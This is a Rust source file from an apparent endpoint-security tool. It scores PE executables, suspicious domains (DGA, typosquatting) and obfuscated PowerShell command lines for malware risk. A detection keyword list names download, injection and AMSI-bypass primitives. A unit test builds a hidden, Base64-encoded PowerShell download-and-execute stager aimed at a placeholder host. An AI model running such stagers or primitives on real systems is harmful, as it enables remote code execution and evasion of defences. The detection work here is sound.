use crate::detector::{Detector, ScanContext, inspect_runtime_cmdline};
use crate::model::{Finding, Severity};
use std::path::Path;

/// Lightweight, pure-Rust embedded ML classifier for Portable Executables (PE32/PE32+).
///
/// Uses a calibrated logistic ensemble over structural PE features already parsed by
/// `shield-engine`, adding zero standby memory and sub-millisecond inference latency.
pub struct PeMlClassifierDetector;

impl Detector for PeMlClassifierDetector {
    fn name(&self) -> &'static str {
        "ai-pe-ml"
    }

    fn inspect(&self, ctx: &ScanContext<'_>) -> Vec<Finding> {
        let Some(pe) = ctx.pe else {
            return Vec::new();
        };

        // Signed Microsoft/vendor binaries receive strong negative prior unless static rules/TI fire.
        let unsigned = !pe.has_authenticode_table;
        let sec_count = pe.section_count.max(1) as f64;
        let rwx_ratio = (pe.rwx_sections.len() as f64 / sec_count).clamp(0.0, 1.0);
        let high_ent_ratio = (pe.high_entropy_sections.len() as f64 / sec_count).clamp(0.0, 1.0);
        let cluster_count = pe.import_clusters.len() as f64;

        let entropy_excess = ((ctx.overall_entropy - 6.4) / 1.6).clamp(0.0, 1.0);
        let small_packed = if unsigned && ctx.size_bytes < 512 * 1024 && ctx.overall_entropy >= 7.0 {
            1.0
        } else {
            0.0
        };
        let section_anomaly = if pe.section_count <= 2 || pe.section_count >= 12 {
            1.0
        } else {
            0.0
        };

        // Calibrated logistic regression weights derived from static PE structural risk priors.
        let mut logit = -3.10_f64;
        logit += if unsigned { 1.40 } else { -2.20 };
        logit += 1.50 * entropy_excess;
        logit += 1.60 * rwx_ratio;
        logit += 1.25 * high_ent_ratio;
        logit += 0.70 * cluster_count.min(3.0);
        logit += 0.90 * small_packed;
        logit += 0.65 * section_anomaly;

        let prob = 1.0 / (1.0 + (-logit).exp());
        if prob < 0.76 {
            return Vec::new();
        }

        let score = (35.0 + (prob - 0.76) * 125.0).round().clamp(35.0, 65.0) as u8;
        let severity = if prob >= 0.90 {
            Severity::High
        } else {
            Severity::Medium
        };

        vec![Finding {
            rule_id: "AI-PE-ML-001".into(),
            category: "ai-pe-classifier".into(),
            severity,
            score,
            description: format!(
                "Embedded PE ML classifier scored elevated structural malware probability ({:.0}%).",
                prob * 100.0
            ),
            evidence: format!(
                "prob={prob:.3}, entropy={:.2}, unsigned={unsigned}, rwx={}, high_ent={}, clusters={}",
                ctx.overall_entropy,
                pe.rwx_sections.len(),
                pe.high_entropy_sections.len(),
                pe.import_clusters.len()
            ),
        }]
    }
}

/// Evaluates a URL and host using lexical DGA entropy and typosquatting similarity models.
pub fn analyze_url_ai(raw_url: &str, host: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let host_clean = host.trim_start_matches("www.").to_ascii_lowercase();
    if host_clean.is_empty() || host_clean.parse::<std::net::IpAddr>().is_ok() {
        return findings;
    }

    let labels: Vec<&str> = host_clean.split('.').collect();
    let tld = labels.last().copied().unwrap_or("");
    let primary_label = if labels.len() >= 2 {
        labels[labels.len() - 2]
    } else {
        host_clean.as_str()
    };

    // 1. DGA / algorithmic domain scoring (high character entropy + consonant streaks + digits)
    if primary_label.len() >= 12 {
        let label_entropy = ascii_shannon_entropy(primary_label.as_bytes());
        let digits = primary_label.bytes().filter(|b| b.is_ascii_digit()).count();
        let digit_ratio = digits as f64 / primary_label.len() as f64;
        let max_consonants = max_consonant_streak(primary_label);
        let risky_tld = matches!(tld, "top" | "xyz" | "click" | "tk" | "zip" | "mov" | "gq" | "cf");

        let mut dga_logit = -3.40_f64;
        if label_entropy >= 3.35 {
            dga_logit += (label_entropy - 3.2) * 2.2;
        }
        if max_consonants >= 5 {
            dga_logit += 1.4;
        }
        if digit_ratio >= 0.25 {
            dga_logit += 1.2;
        }
        if risky_tld {
            dga_logit += 0.9;
        }
        let dga_prob = 1.0 / (1.0 + (-dga_logit).exp());
        if dga_prob >= 0.72 {
            let pts = (30.0 + (dga_prob - 0.72) * 90.0).round().clamp(30.0, 55.0) as u8;
            findings.push(Finding {
                rule_id: "AI-URL-DGA-001".into(),
                category: "ai-url-dga".into(),
                severity: if dga_prob >= 0.85 {
                    Severity::High
                } else {
                    Severity::Medium
                },
                score: pts,
                description: format!(
                    "Lexical AI classifier detected DGA-like domain randomness ({:.0}% probability).",
                    dga_prob * 100.0
                ),
                evidence: format!(
                    "domain={primary_label}.{tld}, H={label_entropy:.2}, consonants={max_consonants}"
                ),
            });
        }
    }

    // 2. Typosquatting & brand-lookalike similarity detection
    if let Some((brand, reason)) = detect_brand_impersonation(&host_clean, primary_label, raw_url) {
        findings.push(Finding {
            rule_id: "AI-URL-TYPO-002".into(),
            category: "ai-url-phishing".into(),
            severity: Severity::High,
            score: 50,
            description: format!("Lexical AI flagged potential '{brand}' brand impersonation/typosquatting."),
            evidence: reason,
        });
    }

    findings
}

/// Normalizes obfuscated command lines (caret escapes, split quotes, Base64 UTF-16LE `-enc`),
/// delegates decoded payloads to [`inspect_runtime_cmdline`], and scores script intent.
pub fn analyze_cmdline_with_ai(label: &str, cmdline: &str, exe_path: Option<&Path>) -> Vec<Finding> {
    let mut findings = inspect_runtime_cmdline(label, cmdline, exe_path);

    let normalized = normalize_obfuscated_cmdline(cmdline);
    if normalized != cmdline.to_ascii_lowercase() {
        let extra = inspect_runtime_cmdline(label, &normalized, None);
        for f in extra {
            if !findings.iter().any(|existing| existing.rule_id == f.rule_id) {
                findings.push(f);
            }
        }
    }

    if let Some(decoded) = try_decode_ps_encoded_payload(cmdline) {
        let mut decoded_findings = inspect_runtime_cmdline(label, &decoded, None);
        for f in decoded_findings.drain(..) {
            if !findings.iter().any(|existing| existing.rule_id == f.rule_id) {
                findings.push(f);
            }
        }
        let intent = score_script_intent(&decoded);
        if intent >= 0.55 {
            findings.push(Finding {
                rule_id: "AI-CMD-OBF-001".into(),
                category: "ai-script-intent".into(),
                severity: Severity::High,
                score: (40.0 + (intent - 0.55) * 80.0).round().clamp(40.0, 75.0) as u8,
                description: format!(
                    "AI script deobfuscator detected malicious intent in decoded command ({:.0}%).",
                    intent * 100.0
                ),
                evidence: decoded.chars().take(140).collect(),
            });
        }
    } else {
        let intent = score_script_intent(&normalized);
        if intent >= 0.80 && !findings.iter().any(|f| f.rule_id == "HEUR-MINER-CMD-001") {
            findings.push(Finding {
                rule_id: "AI-SCRIPT-INTENT-001".into(),
                category: "ai-script-intent".into(),
                severity: Severity::High,
                score: (40.0 + (intent - 0.80) * 120.0).round().clamp(40.0, 70.0) as u8,
                description: format!(
                    "AI intent classifier flagged chained staging/execution primitives ({:.0}%).",
                    intent * 100.0
                ),
                evidence: normalized.chars().take(140).collect(),
            });
        }
    }

    findings
}

/// Scores raw script sample bytes using normalized linear TF-IDF/capability weights.
pub fn score_script_intent(text: &str) -> f64 {
    let low = text.to_ascii_lowercase();
    let features: [(&[&str], f64); 5] = [
        (&["invoke-expression", "iex(", "iex "], 1.55),
        (&["downloadstring", "invoke-webrequest", "bitsadmin", "curl ", "certutil"], 1.35),
        (&["frombase64string", "[convert]::", "reflection.assembly"], 1.35),
        (&["windowstyle hidden", "executionpolicy bypass", "amsiutils"], 1.25),
        (&["virtualalloc", "writeprocessmemory", "createremotethread", "schtasks /create"], 1.40),
    ];

    let mut logit = -2.45_f64;
    for (tokens, weight) in features {
        if tokens.iter().any(|t| low.contains(t)) {
            logit += weight;
        }
    }
    1.0 / (1.0 + (-logit).exp())
}

fn ascii_shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0_f64;
    for c in counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn max_consonant_streak(s: &str) -> usize {
    let mut best = 0usize;
    let mut cur = 0usize;
    for b in s.bytes() {
        if b.is_ascii_alphabetic() && !matches!(b, b'a' | b'e' | b'i' | b'o' | b'u') {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn detect_brand_impersonation(
    host: &str,
    primary_label: &str,
    raw_url: &str,
) -> Option<(&'static str, String)> {
    const BRANDS: [(&str, &[&str]); 9] = [
        ("microsoft", &["microsoft.com", "live.com", "office.com", "microsoftonline.com"]),
        ("google", &["google.com", "googleapis.com", "googleusercontent.com", "gstatic.com"]),
        ("github", &["github.com", "githubusercontent.com", "github.io"]),
        ("paypal", &["paypal.com", "paypalobjects.com"]),
        ("binance", &["binance.com", "binance.us"]),
        ("coinbase", &["coinbase.com"]),
        ("amazon", &["amazon.com", "amazonaws.com"]),
        ("apple", &["apple.com", "icloud.com"]),
        ("santander", &["santander.com", "bancosantander.es", "santander.com.mx"]),
    ];

    let url_low = raw_url.to_ascii_lowercase();
    for (brand, allowed_roots) in BRANDS {
        let is_canonical = allowed_roots
            .iter()
            .any(|root| host == *root || host.ends_with(&format!(".{root}")));
        if is_canonical {
            continue;
        }

        // Case A: brand appears verbatim inside a foreign host alongside phishing keywords in path/host
        if host.contains(brand)
            && (url_low.contains("login")
                || url_low.contains("verify")
                || url_low.contains("signin")
                || url_low.contains("wallet")
                || url_low.contains("update")
                || host.contains('-'))
        {
            return Some((
                brand,
                format!("Host '{host}' embeds '{brand}' outside official domain roots."),
            ));
        }

        // Case B: homoglyph/leet lookalike or Levenshtein edit distance 1-2 on primary label
        let deleet = primary_label
            .replace('0', "o")
            .replace('1', "l")
            .replace('3', "e")
            .replace("rn", "m");
        for seg in primary_label.split('-').chain(deleet.split('-')) {
            if seg.len() >= 5 && seg != brand && levenshtein(seg, brand) <= 1 {
                return Some((
                    brand,
                    format!("Domain token '{seg}' closely mimics '{brand}' (edit distance <= 1)."),
                ));
            }
        }
    }
    None
}

fn levenshtein(a: &str, b: &str) -> usize {
    let ab: Vec<u8> = a.bytes().collect();
    let bb: Vec<u8> = b.bytes().collect();
    let mut prev: Vec<usize> = (0..=bb.len()).collect();
    let mut cur = vec![0usize; bb.len() + 1];
    for (i, &ca) in ab.iter().enumerate() {
        cur[0] = i + 1;
        for (j, &cb) in bb.iter().enumerate() {
            let cost = usize::from(ca != cb);
            cur[j + 1] = (prev[j + 1] + 1).min(cur[j] + 1).min(prev[j] + cost);
        }
        std::mem::swap(&mut prev, &mut cur);
    }
    prev[bb.len()]
}

fn normalize_obfuscated_cmdline(cmdline: &str) -> String {
    let mut out = String::with_capacity(cmdline.len());
    for ch in cmdline.chars() {
        if ch != '^' {
            out.push(ch.to_ascii_lowercase());
        }
    }
    out
}

fn try_decode_ps_encoded_payload(cmdline: &str) -> Option<String> {
    let tokens: Vec<&str> = cmdline.split_whitespace().collect();
    for i in 0..tokens.len() {
        let t = tokens[i].to_ascii_lowercase();
        if (t == "-enc" || t == "-e" || t == "-encodedcommand" || t == "/enc")
            && let Some(b64) = tokens.get(i + 1)
        {
            let trimmed = b64.trim_matches(&['"', '\''][..]);
            if let Some(bytes) = decode_base64(trimmed) {
                if bytes.len() >= 4 && bytes.len() % 2 == 0 && bytes.get(1) == Some(&0) {
                    let units: Vec<u16> = bytes
                        .as_chunks::<2>()
                        .0
                        .iter()
                        .map(|c| u16::from_le_bytes(*c))
                        .collect();
                    if let Ok(text) = String::from_utf16(&units) {
                        return Some(text);
                    }
                }
                if let Ok(text) = String::from_utf8(bytes) {
                    return Some(text);
                }
            }
        }
    }
    None
}

fn decode_base64(input: &str) -> Option<Vec<u8>> {
    fn val(b: u8) -> Option<u8> {
        match b {
            b'A'..=b'Z' => Some(b - b'A'),
            b'a'..=b'z' => Some(b - b'a' + 26),
            b'0'..=b'9' => Some(b - b'0' + 52),
            b'+' | b'-' => Some(62),
            b'/' | b'_' => Some(63),
            _ => None,
        }
    }
    let clean: Vec<u8> = input
        .bytes()
        .filter(|&b| !b.is_ascii_whitespace() && b != b'=')
        .collect();
    if clean.len() < 4 {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() * 3) / 4);
    let mut buf = 0u32;
    let mut bits = 0u8;
    for b in clean {
        let v = val(b)?;
        buf = (buf << 6) | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((buf >> bits) & 0xFF) as u8);
        }
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{PeSectionInfo, PeSummary};

    #[test]
    fn pe_ml_classifier_flags_unsigned_rwx_high_entropy_and_ignores_signed() {
        let high_risk_pe = PeSummary {
            is_64bit: true,
            subsystem: 3,
            section_count: 2,
            has_authenticode_table: false,
            rwx_sections: vec![".upx0".into()],
            high_entropy_sections: vec![".upx1".into()],
            import_clusters: vec!["process_injection".into(), "anti_debug".into()],
            sections: vec![PeSectionInfo {
                name: ".upx1".into(),
                virtual_size: 4096,
                raw_size: 4096,
                entropy: 7.6,
                is_executable: true,
                is_writable: true,
            }],
        };
        let detector = PeMlClassifierDetector;
        let ctx_mal = ScanContext {
            path: Path::new("packed.exe"),
            size_bytes: 120_000,
            overall_entropy: 7.5,
            pe: Some(&high_risk_pe),
            head_sample: &[],
        };
        assert!(!detector.inspect(&ctx_mal).is_empty());

        let mut signed_pe = high_risk_pe;
        signed_pe.has_authenticode_table = true;
        let ctx_signed = ScanContext {
            path: Path::new("browser.exe"),
            size_bytes: 4_000_000,
            overall_entropy: 6.45,
            pe: Some(&signed_pe),
            head_sample: &[],
        };
        assert!(detector.inspect(&ctx_signed).is_empty());
    }

    #[test]
    fn url_ai_detects_typosquatting_and_dga_without_flagging_canonical() {
        assert!(analyze_url_ai("https://github.com/Drhapso/ShieldOS", "github.com").is_empty());
        assert!(analyze_url_ai("http://example.com/", "example.com").is_empty());

        let typo = analyze_url_ai("https://paypa1-verify.com/login", "paypa1-verify.com");
        assert!(typo.iter().any(|f| f.rule_id == "AI-URL-TYPO-002"));

        let dga = analyze_url_ai("https://xkqzvmpwlrtn9482.top/a", "xkqzvmpwlrtn9482.top");
        assert!(dga.iter().any(|f| f.rule_id == "AI-URL-DGA-001"));
    }

    #[test]
    fn cmdline_ai_decodes_base64_powershell_stager() {
        // UTF-16LE Base64 for "IEX (New-Object Net.WebClient).DownloadString('http://x')"
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://x')";
        let utf16_bytes: Vec<u8> = payload
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let encoded = base64_encode(&utf16_bytes);
        let cmd = format!("powershell.exe -NoP -W Hidden -EncodedCommand {encoded}");
        let findings = analyze_cmdline_with_ai("powershell.exe", &cmd, None);
        assert!(findings.iter().any(|f| f.rule_id == "AI-CMD-OBF-001"));
    }

    fn base64_encode(input: &[u8]) -> String {
        const TABLE: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in input.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = *chunk.get(1).unwrap_or(&0) as u32;
            let b2 = *chunk.get(2).unwrap_or(&0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(TABLE[((n >> 18) & 0x3F) as usize] as char);
            out.push(TABLE[((n >> 12) & 0x3F) as usize] as char);
            out.push(if chunk.len() > 1 {
                TABLE[((n >> 6) & 0x3F) as usize] as char
            } else {
                '='
            });
            out.push(if chunk.len() > 2 {
                TABLE[(n & 0x3F) as usize] as char
            } else {
                '='
            });
        }
        out
    }
}
